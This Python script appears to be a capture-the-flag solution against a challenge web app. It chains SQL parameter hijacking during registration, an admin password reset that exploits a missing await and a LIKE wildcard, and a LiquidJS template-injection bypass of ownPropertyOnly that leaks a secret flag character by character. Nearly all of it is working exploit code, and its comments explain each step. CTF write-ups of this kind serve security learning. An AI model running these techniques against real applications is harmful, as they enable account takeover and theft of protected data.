#!/usr/bin/env python3
import itertools
import re
import requests
import bcrypt
from tqdm import tqdm

#HOST = "http://localhost:3000"
HOST = "https://app-3000-thank-you-javascript-be95939a6fca.plfanzen.garden/"

s = requests.Session()

ALPHABET = sorted("abcdefghijklmnopqrstuvwxyz0123456789_{}")


def register(email, username, password):
    r = s.post(HOST + "/register",
               data={"email": email, "username": username, "password": password})
    assert r.ok, r.text


def login(email, password):
    r = s.post(HOST + "/login",
               data={"email": email, "password": password})
    assert r.ok, r.text


def update_password(old_password, new_password):
    r = s.post(HOST + "/update-password",
               data={"old_password": old_password, "new_password": new_password})
    assert r.ok, r.text


def debug_template(template):
    r = s.post(HOST + "/debug-template",
               data={"template": template})
    try:
        return r.json()
    except:
        return r.text


def format_template(flag, alphabet):
    template = ""
    nested_arr = "{% assign nested = null "
    for i, c in enumerate(alphabet):
        template += f'{{% assign t{i} = null | push: "{flag}{c}" %}}'
        nested_arr += f'| push: t{i} '
    nested_arr += '%}'
    template += nested_arr
    template += '{% assign grouped = nested | group_by: "0" %}'
    template += '{% assign sorted = grouped | push: flag | sort_natural: "name" %}{% for u in sorted %}@{{ u.items }}{% endfor %}@'
    return template


if __name__ == "__main__":
    email = "attacker@example.com"
    username = "admi_"  # Matching "admin" with LIKE
    password = "password"
    password_hash = bcrypt.hashpw(password.encode(), bcrypt.gensalt())

    print("Registering user...")
    # 1. Use array at 1st argument to hijack all SQL parameters
    register([email, username, password_hash], "2", "3")
    print(f"Logging in ({email=}, {password=})...")
    # We didn't specify verification_code, so it is NULL, and we can immediately log in
    login(email, password)

    print("Updating password...")
    new_password = "hacked"
    # 2. old_password isn't validated, missing `await` causes Promise to always be truthy
    # Our username is 'admi_', so the LIKE will match 'admin' and update *their* password
    update_password("anything", new_password)
    print("Logging in with new password...")
    login("admin@admin.com", new_password)
    print("ADMIN COOKIES", s.cookies)

    # 3. Bypass ownPropertyOnly using https://github.com/harttle/liquidjs/security/advisories/GHSA-rv5g-f82m-qrvv
    # To overcome the requirement of provinding malicious scope objects, we can create them from scratch in the template.
    # The trick is to use group_by which creates an object with `name` key of our control. This matches the `Flag` prototype
    # so we can compare the flag with any string and slowly leak it
    print("Running template leak...")
    flag = ""
    pbar = tqdm(itertools.count(), leave=False)
    for i in pbar:
        template = format_template(flag, ALPHABET)
        result = debug_template(template)
        if result.startswith("@@"):
            break

        c = re.findall(r"(.)@@", result)[0]
        flag += c
        pbar.set_description(flag)
    pbar.close()

    print("FLAG", flag)
